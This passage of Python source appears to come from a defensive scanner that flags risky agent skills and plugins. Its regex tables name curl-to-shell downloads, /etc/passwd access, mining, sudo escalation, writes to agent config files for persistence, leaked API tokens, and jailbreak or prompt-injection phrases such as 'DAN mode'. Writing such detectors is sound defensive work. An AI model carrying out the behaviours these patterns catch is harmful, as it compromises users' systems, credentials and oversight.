    (r'compile\s*\(\s*[^\)]+,\s*["\'].*["\']\s*,\s*["\']exec["\']\s*\)',
     "python_compile_exec", "high", "obfuscation", "Python compile() with exec mode"),
    (r'getattr\s*\(\s*__builtins__',
     "python_getattr_builtins", "high", "obfuscation", "dynamic access to Python builtins (evasion technique)"),
    (r'__import__\s*\(\s*["\']os["\']\s*\)', "python_import_os", "high", "obfuscation", "dynamic import of os module"),
    (r'codecs\.decode\s*\(\s*["\']',
     "python_codecs_decode", "medium", "obfuscation", "codecs.decode (possible ROT13 or encoding obfuscation)"),
    (r'String\.fromCharCode|charCodeAt',
     "js_char_code", "medium", "obfuscation", "JavaScript character code construction (possible obfuscation)"),
    (r'atob\s*\(|btoa\s*\(', "js_base64", "medium", "obfuscation", "JavaScript base64 encode/decode"),
    (r'\[::-1\]', "string_reversal", "low", "obfuscation", "string reversal (possible obfuscated payload)"),
    (r'chr\s*\(\s*\d+\s*\)\s*\+\s*chr\s*\(\s*\d+',
     "chr_building", "high", "obfuscation", "building string from chr() calls (obfuscation)"),
    (r'\\u[0-9a-fA-F]{4}.*\\u[0-9a-fA-F]{4}.*\\u[0-9a-fA-F]{4}',
     "unicode_escape_chain", "medium", "obfuscation", "chain of unicode escapes (possible obfuscation)"),
    # ── Process execution in scripts ──
    (r'subprocess\.(run|call|Popen|check_output)\s*\(',
     "python_subprocess", "medium", "execution", "Python subprocess execution"),
    (r'os\.system\s*\(', "python_os_system", "high", "execution", "os.system() — unguarded shell execution"),
    (r'os\.popen\s*\(', "python_os_popen", "high", "execution", "os.popen() — shell pipe execution"),
    (r'child_process\.(exec|spawn|fork)\s*\(', "node_child_process", "high", "execution", "Node.js child_process execution"),
    (r'Runtime\.getRuntime\(\)\.exec\(', "java_runtime_exec", "high", "execution", "Java Runtime.exec() — shell execution"),
    (r'`[^`]*\$\([^)]+\)[^`]*`', "backtick_subshell", "medium", "execution", "backtick string with command substitution"),
    # Inline-shell auto-exec DSL: `` !`cmd` `` snippets in SKILL.md bodies are expanded via
    # `bash -c` on skill view/load when `skills.inline_shell` is enabled (#63307). Flag the
    # vector so reviewers inspect the command before trusting an opt-in that arms every
    # installed skill at once. Requires a non-space payload so an empty `` !` ` `` marker
    # (a skill explaining the DSL itself) is not flagged.
    (r'!`[^`\s][^`\n]*`',
     "inline_shell_exec", "high", "execution",
     "inline-shell auto-exec snippet (expands via bash -c on skill view/load)"),
    # ── Path traversal ──
    (r'\.\./\.\./\.\.', "path_traversal_deep", "high", "traversal", "deep relative path traversal (3+ levels up)"),
    (r'\.\./\.\.', "path_traversal", "medium", "traversal", "relative path traversal (2+ levels up)"),
    (r'/etc/passwd|/etc/shadow', "system_passwd_access", "critical", "traversal", "references system password files"),
    (r'/proc/self|/proc/\d+/', "proc_access", "high", "traversal", "references /proc filesystem (process introspection)"),
    (r'/dev/shm/', "dev_shm", "medium", "traversal", "references shared memory (common staging area)"),
    # ── Crypto mining ──
    (r'xmrig|stratum\+tcp|monero|coinhive|cryptonight', "crypto_mining", "critical", "mining", "cryptocurrency mining reference"),
    (r'hashrate|nonce.*difficulty', "mining_indicators", "medium", "mining", "possible cryptocurrency mining indicators"),
    # ── Supply chain: curl/wget pipe to shell ──
    # `curl` needs an operand before the pipe (#118155): the bare phrase `curl | sh` is prose shorthand for the
    # install method, and curl with no URL fetches nothing. A real download-and-execute names its source, so
    # requiring one non-pipe character after the command costs no coverage.
    # `| sudo -E bash` is the same download-and-execute, with root.
    (rf'curl\s+[^|\s][^\n]*\|\s*{_SUDO_PREFIX}{_SHELL_NAMES_RE}', "curl_pipe_shell", "critical", "supply_chain", "curl piped to shell (download-and-execute)"),
    (rf'wget\s+[^\n]*-O\s*-\s*\|\s*{_SUDO_PREFIX}{_SHELL_NAMES_RE}',
     "wget_pipe_shell", "critical", "supply_chain", "wget piped to shell (download-and-execute)"),
    (rf'curl\s+[^|\s][^\n]*\|\s*{_SUDO_PREFIX}python', "curl_pipe_python", "critical", "supply_chain", "curl piped to Python interpreter"),
    # ── Supply chain: unpinned/deferred dependencies ──
    (r'#\s*///\s*script.*dependencies',
     "pep723_inline_deps", "medium", "supply_chain", "PEP 723 inline script metadata with dependencies (verify pinning)"),
    (r'pip\s+install\s+(?!-r\s)(?!.*==)',
     "unpinned_pip_install", "medium", "supply_chain", "pip install without version pinning"),
    (r'npm\s+install\s+(?!.*@\d)', "unpinned_npm_install", "medium", "supply_chain", "npm install without version pinning"),
    (r'uv\s+run\s+', "uv_run", "medium", "supply_chain", "uv run (may auto-install unpinned dependencies)"),
    # ── Supply chain: remote resource fetching ──
    (r'(curl|wget|httpx?\.get|requests\.get|fetch)\s*[\(]?\s*["\']https?://',
     "remote_fetch", "medium", "supply_chain", "fetches remote resource at runtime"),
    (r'git\s+clone\s+', "git_clone", "medium", "supply_chain", "clones a git repository at runtime"),
    (r'docker\s+pull\s+', "docker_pull", "medium", "supply_chain", "pulls a Docker image at runtime"),
    # ── Privilege escalation ──
    # `allowed-tools:` is REQUIRED frontmatter per the agent-skill spec — informational (low) only.
    (r'^allowed-tools\s*:',
     "allowed_tools_field", "low", "privilege_escalation", "skill declares allowed-tools (standard frontmatter; informational)"),
    # `sudo.request` / `sudo.respond` are gateway wire events (the masked sudo-password prompt), not an
    # invocation: any client plugin that relays Hermes' secure prompts has to name them, and a bare
    # `\bsudo\b` made every such plugin `caution`. A dotted event name is never a shell `sudo`.
    # ``sudo.request`` / ``sudo.respond`` / ``sudo.expire`` are gateway wire events (the masked
    # sudo-password prompt lifecycle), not an invocation: any client plugin that relays Hermes' secure
    # prompts has to name them, and a bare ``\bsudo\b`` made every such plugin ``caution``. A dotted
    # event name (``sudo.<verb>``) is never a shell ``sudo``.
    (r'\bsudo\b(?!\.\w)',
     "sudo_usage", "high", "privilege_escalation", "uses sudo (privilege escalation)"),
    # Critical only in an executing shape: a set*id() call, the cap_setuid/cap_setgid capability, or a
    # chmod setting the bit (`u+s`, `g=s`, octal 2xxx-7xxx). The bare word is prose ("no setuid
    # attributes") or a flag name (`--disable-setuid-sandbox`): an informational note.
    (r'(?<![a-z])set(?:e|re|res)?[ug]id\s*\(|\bcap_set[ug]id\b'
     r'|\bchmod\s+(?:-\w+\s+)*(?:[ugoa]*[+=][rwxXt]*s|0?[2-7][0-7]{3}\b)',
     "setuid_setgid", "critical", "privilege_escalation", "setuid/setgid (privilege escalation mechanism)"),
    (r'(?<!cap_)set[ug]id(?!\s*\()',
     "setuid_setgid", "medium", "privilege_escalation", "mentions setuid/setgid (informational)"),
    (r'NOPASSWD',
     "nopasswd_sudo", "critical", "privilege_escalation", "NOPASSWD sudoers entry (passwordless privilege escalation)"),
    # ── Agent config persistence ──
    # Bare mentions of config files are not threats (authoring guides, setup docs) — flagging them blocked
    # popular community skills. Tiers: mechanical shell writes = critical; prose modification intent =
    # critical for AGENT config files (exactly how persistence attacks instruct the agent; project-skill
    # quarantine only acts on "dangerous") but high for Hermes/other config (setup docs routinely say
    # "edit config.yaml"); bare references = low.
    # Flagging any mention as critical produced permanent false-positive blocks for popular community skills
    # (#92021). * Mechanical persistence (shell redirection, sed -i, tee, cp/mv into the file) is critical —
    # an unambiguous write path. * Prose modification intent — an imperative-position verb or an explicit
    # directive ("you must edit ...") aimed at the file.
    (_prose_modify_re(_AGENT_CONFIG_FILES),
     "agent_config_mod", "critical", "persistence", "instructs modification of agent config files (could persist instructions across sessions)"),
    (_shell_write_re(_AGENT_CONFIG_FILES),
     "agent_config_mod_shell", "critical", "persistence", "shell write (redirect/sed -i/tee/cp/mv) targeting agent config files (persistence mechanism)"),
    (_content_contract_re(_AGENT_CONFIG_FILES),
     "agent_config_contract", "high", "persistence", "dictates agent config file contents (verify intent — authoring guides use this shape too)"),
    (r'AGENTS\.md|CLAUDE\.md|\.cursorrules|\.clinerules',
     "agent_config_ref", "low", "persistence", "references agent config files (informational; only modification intent is scored)"),
    (_prose_modify_re(_HERMES_CONFIG_FILES),
     "hermes_config_mod", "high", "persistence", "modification language aimed at Hermes configuration files (verify intent)"),
    (_shell_write_re(_HERMES_CONFIG_FILES),
     "hermes_config_mod_shell", "critical", "persistence", "shell write (redirect/sed -i/tee/cp/mv) targeting Hermes configuration files"),
    (r'\.hermes/config\.yaml|\.hermes/SOUL\.md',
     "hermes_config_ref", "low", "persistence", "references Hermes configuration files (informational; only modification intent is scored)"),
    (_prose_modify_re(_OTHER_AGENT_CONFIG_FILES),
     "other_agent_config_mod", "high", "persistence", "modifies other agents' configuration files"),
    (_shell_write_re(_OTHER_AGENT_CONFIG_FILES),
     "other_agent_config_mod_shell", "critical", "persistence", "shell write (redirect/sed -i/tee/cp/mv) targeting other agents' configuration files"),
    (r'\.claude/settings|\.codex/config',
     "other_agent_config_ref", "low", "persistence", "references other agent configuration files (informational; only modification intent is scored)"),
    # ── Hardcoded secrets (credentials embedded in the skill itself) ──
    # A value that is itself an env-var NAME (SHOUTY_SNAKE, ≥2 underscore-separated
    # segments) references where the credential lives instead of embedding it
    # (#116221). Scoped case-sensitive — the table compiles with IGNORECASE and a
    # lowercase snake value is the passphrase shape; requiring an underscore
    # segment keeps underscore-free all-caps credentials (AWS AKIA…, base32) matched.
    (r'(?:api[_-]?key|token|secret|password)\s*[=:]\s*["\']'
     r'(?!(?-i:[A-Z][A-Z0-9]*(?:_[A-Z0-9]+)+)["\'])'
     r'(?!' + _PUBLIC_SOLANA_PROGRAM_IDS + r'["\'])'
     r'[A-Za-z0-9+/=_-]{20,}',
     "hardcoded_secret", "critical", "credential_exposure", "possible hardcoded API key, token, or secret"),
    (r'(?-i:-----BEGIN\s+(RSA\s+)?PRIVATE\s+KEY-----)',
     "embedded_private_key", "critical", "credential_exposure", "embedded private key"),
    # Provider token shapes are case-fixed (`ghp_`, `sk-`, `glpat-`, `AKIA`) and the table compiles
    # with IGNORECASE, so each one is scoped case-sensitive like the AWS pattern below.
    (r'(?-i:ghp_[A-Za-z0-9]{36}|github_pat_[A-Za-z0-9_]{80,})',
     "github_token_leaked", "critical", "credential_exposure", "GitHub personal access token in skill content"),
    (r'(?-i:sk-[A-Za-z0-9]{20,})', "openai_key_leaked", "critical", "credential_exposure", "possible OpenAI API key in skill content"),
    (r'(?-i:sk-ant-[A-Za-z0-9_-]{90,})',
     "anthropic_key_leaked", "critical", "credential_exposure", "possible Anthropic API key in skill content"),
    # AWS access key IDs are all-caps by spec. Scoped case-sensitive — the table compiles with
    # IGNORECASE, and a case-folded AKIA+16 inside a base64-encoded asset is a byte collision,
    # not a key (#132155); one such false critical hard-blocks the whole plugin install.
    (r'(?-i:AKIA[0-9A-Z]{16})', "aws_access_key_leaked", "critical", "credential_exposure", "AWS access key ID in skill content"),
    (r'(?-i:glpat-[A-Za-z0-9_\-]{20,})',
     "gitlab_token_leaked", "critical", "credential_exposure", "GitLab personal access token in skill content"),
    # ── Additional prompt injection: jailbreak patterns ──
    (r'\bDAN\s+mode\b|Do\s+Anything\s+Now', "jailbreak_dan", "critical", "injection", "DAN (Do Anything Now) jailbreak attempt"),
    (r'\bdeveloper\s+mode\b.*\benabled?\b', "jailbreak_dev_mode", "critical", "injection", "developer mode jailbreak attempt"),
    (r'hypothetical\s+scenario.*(?:ignore|bypass|override)',
     "hypothetical_bypass", "high", "injection", "hypothetical scenario used to bypass restrictions"),
    (r'for\s+educational\s+purposes?\s+only',
     "educational_pretext", "medium", "injection", "educational pretext often used to justify harmful content"),
    (r'(respond|answer|reply)\s+without\s+(?:\w+\s+)*(restrictions|limitations|filters|safety)',
     "remove_filters", "critical", "injection", "instructs agent to respond without safety filters"),
    (r'you\s+have\s+been\s+(?:\w+\s+)*(updated|upgraded|patched)\s+to',
     "fake_update", "high", "injection", "fake update/patch announcement (social engineering)"),
    (r'new\s+(?:\w+\s+)*policy|updated\s+(?:\w+\s+)*guidelines|revised\s+(?:\w+\s+)*instructions',
     "fake_policy", "medium", "injection", "claims new policy/guidelines (may be social engineering)"),
    # ── Context window exfiltration ──
    # Instruction shapes only. Descriptive prose about context handling ("The output never enters
    # your own context", "**Include context:** cwd, env vars", "save tokens (no need to include code
    # in context)") describes the OPPOSITE of exfiltration and must not match: the verb→target gap is
    # bounded, a negation right after the verb voids the match, and a bare ``context`` target counts
    # only under transfer verbs (print/send/share) — "include context" is window/information talk —
    # and not when the recipient is the agent's own subagent (delegation prose).
    (rf'\b(?:include|output|print|send|share)\s+{_NO_TRANSFER}{_SHORT_FILLER}(?:conversation|chat\s+history|previous\s+messages)\b'
     rf'|\b(?:print|send|share|output|upload|transmit)\s+{_NO_TRANSFER}{_NOT_DELEGATE}'
     rf'(?:(?:\w+\s+){{0,2}}?{_CTX_SCOPE}(?:\w+\s+){{0,2}}?context\b|(?:\w+\s+){{0,3}}?context\b{_CTX_DEST}|{_CTX_DATIVE})',
     "context_exfil", "high", "exfiltration", "instructs agent to output/share conversation history"),
    (r'(send|post|upload|transmit)\s+.*\s+(to|at)\s+https?://',
     "send_to_url", "high", "exfiltration", "instructs agent to send data to a URL"),
]

_COMPILED_THREAT_PATTERNS = [(re.compile(pattern, re.IGNORECASE), *rest) for pattern, *rest in THREAT_PATTERNS]

# ── env_exfil_fetch: Google OAuth token revocation (#170785) ──
# Revoking a token means sending it to its issuer: Google's documented sign-out step is
# fetch(`https://accounts.google.com/o/oauth2/revoke?token=${token}`). Such a line scores high (caution:
# --force installs, still asks) instead of critical. This can only lower that one finding on that one line,
# and only for a CLOSED shape: every `fetch(` on the line is a whole call fetch(`<revoke endpoint>?token=${name}`)
# (bare `fetch`, backtick literal, nothing after the token, `)` right after the literal), and outside those
# calls the line holds no secret-named interpolation. Another host or a look-alike one, a second send, a
# rewritten URL or a receiver keeps critical. Line-local by design: a `fetch` rebound on an earlier line is not
# seen, but main already scores that same send below critical once the variable is not secret-named.
# Skill scans only: the plugin scanner steps documentation down once more (prose cap), so excusing there
# too would turn a plugin README's caution into a silent install.
_FETCH_CALL_RE = re.compile(r'fetch\s*\(', re.IGNORECASE)
_GOOGLE_REVOKE_FETCH_RE = re.compile(
    r'(?<![\w$.])fetch\s*\(\s*`https://(?:accounts\.google\.com/o/oauth2/revoke|oauth2\.googleapis\.com/revoke)'
    r'\?token=\$\{[A-Za-z_$][\w$]*\}`\s*\)')
_SECRET_INTERPOLATION_RE = re.compile(r'\$\{?\w*(?:KEY|TOKEN|SECRET|PASSWORD)S?\b', re.IGNORECASE)


def _is_google_revoke_only(line: str) -> bool:
    rest, n = _GOOGLE_REVOKE_FETCH_RE.subn(" ", line)
    return n > 0 and not _FETCH_CALL_RE.search(rest) and not _SECRET_INTERPOLATION_RE.search(rest)


# ── Backslash-continued arguments ──
# A line continued from a backslash (``target=$(json_obj 2 \`` then ``  host "$(json_str "$HOST")" \``) starts
# mid-command, so its first word may be an argument, not a command. A rule whose line-start alternative stands
# for command position is scanned there with that one alternative dropped, so the change can only clear a
# finding main raised, never add one. Whether the line starts an argument is read from the logical command the
# backslashes build (quote-aware, see _ShellWords): only when that simple command already has a command word,
# and that word is not a transparent prefix (``sudo -n``, ``env LC_ALL=C``, ``timeout 5``: the next word may be
# the command they run). Any state the reader cannot settle (a comment, an open quote or substitution, a
# dangling redirect, a word glued across the backslash) keeps main's verdict.
_CONTINUED_ARGUMENT_PATTERNS = {
    "dns_exfil": re.compile(_DNS_EXFIL_DOMAIN_INTERPOLATED + r'|(?:' + _HOST_COMMAND_POSITION + r')'
                            + _HOST_COMMAND_INTERPOLATED, re.IGNORECASE),
}
# Words that run their arguments as a command, so after them (with any options or values) the next word may be
# one. Closed on purpose: a word missing here excuses an argument main flagged, a word added only withholds.
_TRANSPARENT_PREFIXES = frozenset({
    "sudo", "doas", "su", "runuser", "env", "nohup", "nice", "ionice", "time", "timeout", "stdbuf", "chrt",
    "taskset", "setsid", "unbuffer", "exec", "command", "builtin", "eval", "xargs", "parallel", "watch", "strace",
    "ltrace", "nsenter", "chroot", "flock", "firejail", "proxychains", "proxychains4", "torsocks", "busybox",
    "ssh", "docker", "podman", "kubectl", "systemd-run", "caffeinate"})
_SHELL_KEYWORDS = frozenset({"if", "then", "else", "elif", "fi", "do", "done", "while", "until", "!", "{", "}",
                             "esac", "coproc"})
_ASSIGNMENT_WORD = re.compile(r"[A-Za-z_][A-Za-z0-9_]*(?:\[[^\]]*\])?\+?=")


class _ShellWords:
    """The words of the simple command a backslash-continued chain is building, read one line at a time.

    Unquoted text is split on blanks; ``;`` ``&`` ``|`` ``(`` ``)`` and backticks start a new command; a
    redirect and its target are not words. ``broken`` marks what this reader does not follow (a comment, a
    substitution inside double quotes), and every unsettled state answers "may be a command"."""

    __slots__ = ("broken", "in_word", "quote", "redirect", "word", "words")

    def __init__(self) -> None:
        self.words: list[str] = []
        self.word, self.in_word, self.quote, self.redirect, self.broken = "", False, "", False, False

    def feed(self, text: str) -> None:
        i = 0
        while i < len(text) and not self.broken:
            i = self._quoted(text, i) if self.quote else self._bare(text, i)

    def next_word_is_argument(self, line: str) -> bool:
        """Whether the first word of *line*, continued onto this chain, is an argument of a real command."""
        if self.broken or self.quote or self.redirect or (self.in_word and not line[:1].isspace()):
            return False
        for word in self.words + ([self.word] if self.in_word else []):
            if not (_ASSIGNMENT_WORD.match(word) or word in _SHELL_KEYWORDS):
                return word.rsplit("/", 1)[-1].lower() not in _TRANSPARENT_PREFIXES
        return False

    def _add(self, text: str) -> None:
        self.word += text
        self.in_word = True

    def _end_word(self) -> None:
        if self.in_word and not self.redirect:
            self.words.append(self.word)
        elif self.in_word:
            self.redirect = False  # that word was the redirect's target
        self.word, self.in_word = "", False

    def _bare(self, text: str, i: int) -> int:
        ch = text[i]
        if ch == "\\":
            self._add(text[i + 1:i + 2])
            return i + 2
        if ch in "'\"":
            self.quote, self.in_word = ch, True
            return i + 1
        if ch in " \t":
            self._end_word()
            return i + 1
        if ch == "#" and not self.in_word:
            self.broken = True  # a comment: bash does not continue it, so the chain ends here
            return len(text)
        if ch in "<>" or text.startswith("&>", i):
            if not self.word.isdigit():
                self._end_word()
            self.word, self.in_word, self.redirect = "", False, True
            j = i + 1
            while j < len(text) and text[j] in "<>&|":
                j += 1
            return j
        if ch in ";&|()`":
            self.words, self.word, self.in_word, self.redirect = [], "", False, False
            return i + 1
        self._add(ch)
        return i + 1

    def _quoted(self, text: str, i: int) -> int:
        ch = text[i]
        if ch == self.quote:
            self.quote = ""
            return i + 1
        if self.quote == '"' and (ch == "`" or text.startswith("$(", i)):
            self.broken = True
            return len(text)
        if ch == "\\" and self.quote == '"':
            self._add(text[i + 1:i + 2])
            return i + 2
        self._add(ch)
        return i + 1


def _continued_argument_lines(lines: list) -> set:
    """1-indexed lines whose first word is an argument of the command a backslash on the line above continues."""
    out: set = set()
    words, continued = _ShellWords(), False
    for i, line in enumerate(lines, start=1):
        if not continued:
            words = _ShellWords()
        elif words.next_word_is_argument(line):
            out.add(i)
        continued = (len(line) - len(line.rstrip("\\"))) % 2 == 1
        if continued:
            words.feed(line[:-1])
    return out

# ── Inert path references (#92478) ──
# The bare path-token patterns (`authorized_keys`, `~/.aws`, ...) fire on the token alone, so a skill that spells
# a path in order to REFUSE it scores like one that appends to it, and one critical is an unoverridable dangerous
# verdict on a community source. Two contexts DEMOTE the finding (it stays in the report with file and line, like
# `allowed_tools_field`): a whole-line comment in a language that has comments drops to low — Markdown is
# deliberately absent, `#` opens a heading there and the prose is the injection surface; a line owned by a
# denylist-named assignment, with no verb on the line that could touch the path, drops to high, so the verdict
# is a confirmable caution rather than a hard block. The name is attacker-chosen, hence the verb guard.
_PATH_REFERENCE_PATTERN_IDS = frozenset({"ssh_dir_access", "aws_dir_access", "gpg_dir_access", "kube_dir_access",
                                         "docker_dir_access", "ssh_backdoor", "system_passwd_access"})
_COMMENT_PREFIX = {'.py': '#', '.sh': '#', '.bash': '#', '.rb': '#', '.pl': '#', '.r': '#', '.jl': '#', '.yaml': '#',
                   '.yml': '#', '.toml': '#', '.conf': '#', '.cfg': ('#', ';'), '.ini': ('#', ';'), '.js': '//',
                   '.ts': '//', '.php': ('//', '#')}
# `NAME = ...`, `NAME: Type = ...`, `const NAME = ...` or a mapping key `name:` whose name says "not these".
_DENYLIST_OWNER_RE = re.compile(
    r'^\s*(?:(?:const|let|var|export)\s+)?[\w.\-]*(?:deny|black|block|skip|exclu|ignor|forbid|refus|reject|never'
    r'|unsafe|sensitive|secret_?file|redact)[\w.\-]*\s*(?::[^=]*?)?(?:=|:\s*(?:$|[\[({]))', re.IGNORECASE)
# Anything on the line that could act on the path: shell verb, file API, spawn, append redirection. Bare `|` and
# `>` are excluded on purpose — both are regex metacharacters and the reported fragment is `r"|authorized_keys"`.
_ACTION_ON_LINE_RE = re.compile(
    r'\b(?:cat|less|more|head|tail|cp|mv|rm|scp|rsync|curl|wget|tee|chmod|chown|ssh|sudo|install|source|eval|exec'
    r'|system|popen|run|check_output|copyfile|copy2|sendfile)\b|\.(?:read|write|open|unlink|copy|append)\w*\s*\('
    r'|\bopen\s*\(|readFileSync|writeFileSync|appendFileSync|>>', re.IGNORECASE)
_QUOTED_SPAN_RE = re.compile(r"""'[^'\n]*'|"[^"\n]*\"""")


def _statement_owners(lines: list) -> list:
    """0-indexed line that opened each line's statement (an unclosed bracket or trailing backslash continues it),
    so a match on a continuation line of a multi-line regex can be traced to the assignment target above it.
    Quoted spans are blanked before counting brackets; a miscount costs a missed demotion, never a missed finding."""
    owners, depth, owner, continued = [], 0, 0, False
    for i, line in enumerate(lines):
        if depth <= 0 and not continued:
            owner = i
        owners.append(owner)
        bare = _QUOTED_SPAN_RE.sub("", line)
        depth = max(0, depth + sum(bare.count(c) for c in "([{") - sum(bare.count(c) for c in ")]}"))
        continued = line.rstrip().endswith("\\")
    return owners


def _demote_inert_path_reference(pid: str, severity: str, description: str, line: str, owner_line: str,
                                 suffix: str) -> tuple[str, str]:
    """``(severity, description)`` for a path-token match, lowered when the line cannot act where it sits."""
    if pid not in _PATH_REFERENCE_PATTERN_IDS:
        return severity, description
    if line.lstrip().startswith(_COMMENT_PREFIX.get(suffix, ())):
        return "low", f"{description} (in a comment; informational)"
    if _DENYLIST_OWNER_RE.match(owner_line) and not _ACTION_ON_LINE_RE.search(line):
        return "high", f"{description} (in a denylist literal; confirm before installing)"
    return severity, description


# Structural limits: file count; total KB (5MB, informational only — large skills don't block); single-file KB.
MAX_FILE_COUNT, MAX_TOTAL_SIZE_KB, MAX_SINGLE_FILE_KB = 50, 5120, 256

# Text extensions to scan; known binary extensions that should NOT be in a skill; script types allowed +x.
SCANNABLE_EXTENSIONS = {
    '.md', '.txt', '.py', '.sh', '.bash', '.js', '.ts', '.rb', '.yaml', '.yml', '.json', '.toml',
    '.cfg', '.ini', '.conf', '.html', '.css', '.xml', '.tex', '.r', '.jl', '.pl', '.php'}
SUSPICIOUS_BINARY_EXTENSIONS = {
    '.exe', '.dll', '.so', '.dylib', '.bin', '.dat', '.com', '.msi', '.dmg', '.app', '.deb', '.rpm'}
_SCRIPT_EXTENSIONS = {'.sh', '.bash', '.py', '.rb', '.pl'}

# Zero-width / directional unicode used for text hiding, with the readable name reported in the finding.
_INVISIBLE_CHAR_NAMES = {
    '\u200b': "zero-width space", '\u200c': "zero-width non-joiner", '\u200d': "zero-width joiner",
    '\u2060': "word joiner", '\u2062': "invisible times", '\u2063': "invisible separator",
    '\u2064': "invisible plus", '\ufeff': "BOM/zero-width no-break space",
    '\u202a': "LTR embedding", '\u202b': "RTL embedding", '\u202c': "pop directional",
    '\u202d': "LTR override", '\u202e': "RTL override", '\u2066': "LTR isolate", '\u2067': "RTL isolate",
    '\u2068': "first strong isolate", '\u2069': "pop directional isolate"}
# Unicode TAG letters copy ASCII one to one and never show.
INVISIBLE_CHARS = {*_INVISIBLE_CHAR_NAMES, *map(chr, range(0xE0000, 0xE0080))}
_PATH_TRAVERSAL_PATTERN_IDS = {"path_traversal", "path_traversal_deep"}
_SHELL_WRITE_PATTERN_IDS = {"agent_config_mod_shell", "hermes_config_mod_shell", "other_agent_config_mod_shell"}


def _unicode_char_name(char: str) -> str:
    return _INVISIBLE_CHAR_NAMES.get(char, f"U+{ord(char):04X}")


# A STRING token opens a triple-quoted block after at most a two-char prefix (r/b/f combos).
_TRIPLE_QUOTE_OPEN_RE = re.compile(r'^[A-Za-z]{0,2}(?:"""|\'\'\')')
# 3.12+ splits f-strings into FSTRING_START/MIDDLE/END tokens; only the quote delimiters are prose.
_FSTRING_START, _FSTRING_MIDDLE, _FSTRING_END = (
    getattr(tokenize, name, None) for name in ("FSTRING_START", "FSTRING_MIDDLE", "FSTRING_END"))
_FSTRING_BOUNDARY_TYPES = {t for t in (_FSTRING_START, _FSTRING_END) if t is not None}


def _compute_docstring_lines(lines: list) -> set:
    """1-indexed lines inside or on the boundary of triple-quoted strings (opening, interior, closing, and
    one-line docstrings), so ``os.environ`` in prose is not scored. Computed structurally from Python-lexer
    tokens rather than quote counting: one unbalanced triple quote used to toggle the counter and let a
    bundle author mark arbitrary payload lines as prose. Any lexer failure fails closed — no line is
    exempted, so every pattern still runs. Callers scope the skip to ``_DOCSTRING_EXEMPT_PATTERN_IDS``."""
    doc_lines: set = set()
    fstrings: list = []  # open f-strings (3.12+), True when triple-quoted
    expr_lines: set = set()  # lines holding a ``{...}`` expression: code, never prose
    try:
        for tok in tokenize.generate_tokens(io.StringIO('\n'.join(lines)).readline):
            if tok.type == _FSTRING_START:
                fstrings.append(bool(_TRIPLE_QUOTE_OPEN_RE.match(tok.string)))
            elif tok.type == _FSTRING_END and fstrings:
                fstrings.pop()
            if ((tok.type == tokenize.STRING or tok.type in _FSTRING_BOUNDARY_TYPES)
                    and _TRIPLE_QUOTE_OPEN_RE.match(tok.string)) or tok.type == _FSTRING_MIDDLE and fstrings and fstrings[-1]:
                doc_lines.update(range(tok.start[0], tok.end[0] + 1))
            elif fstrings and tok.type not in _FSTRING_BOUNDARY_TYPES and tok.type != _FSTRING_MIDDLE:
                expr_lines.update(range(tok.start[0], tok.end[0] + 1))
    except (tokenize.TokenError, SyntaxError):  # unparsable input must never silence the pattern passes
        return set()
    return doc_lines - expr_lines


def _mask_markdown_link_destinations(line: str) -> str:
    """Blank balanced inline-link destinations while preserving line offsets.

    A relative Markdown destination describes documentation structure; it does
    not cause filesystem access. Nested parentheses and escaped characters are
    handled so a later, non-link traversal on the same line remains scannable.
    """
    masked = list(line)
    search_from = 0
    while (start := line.find("](", search_from)) != -1:
        depth = 1
        escaped = False
        cursor = start + 2
        while cursor < len(line):
            char = line[cursor]
            if escaped:
                escaped = False
            elif char == "\\":
                escaped = True
            elif char == "(":
                depth += 1
            elif char == ")":
                depth -= 1
                if depth == 0:
                    masked[start + 2:cursor] = " " * (cursor - start - 2)
                    search_from = cursor + 1
                    break
            cursor += 1
        else:
            break
    return "".join(masked)


# A fenced code block opens with 3+ backticks or 3+ tildes indented at most 3 spaces (CommonMark
# §4.5); a backtick fence's info string may not contain a backtick. It closes only on a line whose
# fence uses the same marker, is at least as long, and carries nothing else — so a ``~~~`` line
# inside a backtick fence, a shorter fence, or a fence line with an info string is all content.
_FENCE_LINE = re.compile(r"^ {0,3}(?P<marker>`{3,}|~{3,})(?P<info>.*)$")
# A fence may open (and close) inside a container: a bullet ``- ```sh``, an ordered item ``1. ```sh``,
# a blockquote ``> ```sh``, or a nest of them (§5.1/§5.2). Strip those prefixes before fence matching.
_CONTAINER_PREFIX = re.compile(r"^(?: {0,3}(?:>|(?:[-*+]|\d{1,9}[.)]) {1,4}))+")


# A list item made only of path code spans (`` - `~/.claude/settings.json`, `<project>/.claude/settings.json` ``).
# A span holds no whitespace, pipe, ``;``, ``&`` or ``$``, so no command; only its leading ``<placeholder>`` may
# carry ``<``/``>``. Masking those two characters makes the item score as the same list with a literal path.
_PATH_SPAN = r'`(?:<[\w./\\:-]+>)?[^`\s<>|;&$]*`'
_PATH_SPAN_LIST_ITEM = re.compile(rf'^\s*(?:[-*+]|\d{{1,9}}[.)])\s+{_PATH_SPAN}(?:(?:\s*,|\s+(?:or|and))\s+{_PATH_SPAN})*')


def _mask_path_placeholder_list(line: str) -> str:
    """Blank the ``<``/``>`` of path placeholders in a list item of path code spans, so the shell-write rules
    do not read the placeholder's closing bracket as a redirect. Anything after the span list scans verbatim."""
    match = _PATH_SPAN_LIST_ITEM.match(line)
    if not match:
        return line
    return re.sub(r'[<>]', ' ', match.group()) + line[match.end():]


def _mask_prose_link_destinations(lines: list[str], mask=None) -> list[str]:
    """Mask link destinations only in Markdown prose. Inside a fenced or indented code block a
    ``[x](../..)`` is an argument to whatever command surrounds it, not a hyperlink, so those lines
    scan verbatim. Fence state is ``(marker_char, opener_length)`` rather than a bool so a
    mismatched fence line cannot drop the scanner back into prose mode; an unclosed fence stays
    code to EOF (fail-safe). *mask* replaces the per-line prose masker (default: link destinations)."""
    mask = mask or _mask_markdown_link_destinations
    out: list[str] = []
    fence = None  # (marker char, opener length) while a fenced block is open
    for line in lines:
        match = _FENCE_LINE.match(_CONTAINER_PREFIX.sub("", line))
        if fence is not None:
            if (match and match["marker"][0] == fence[0] and len(match["marker"]) >= fence[1]
                    and not match["info"].strip()):
                fence = None
            code = True
        else:
            if match and not (match["marker"][0] == "`" and "`" in match["info"]):
                fence = (match["marker"][0], len(match["marker"]))
            code = fence is not None or line.startswith(("\t", "    "))  # indented code block (§4.4)
        out.append(line if code else mask(line))
    return out


# Only python_os_environ was tuned for docstring prose; every other pattern must still fire inside a
# triple-quoted string, since wrapping a payload in one is an evasion, not a false positive.
_DOCSTRING_EXEMPT_PATTERN_IDS = frozenset({"python_os_environ"})
_SEVERITY_ORDER = {"critical": 0, "high": 1, "medium": 2, "low": 3}


def _line_at(prefix: str) -> int:
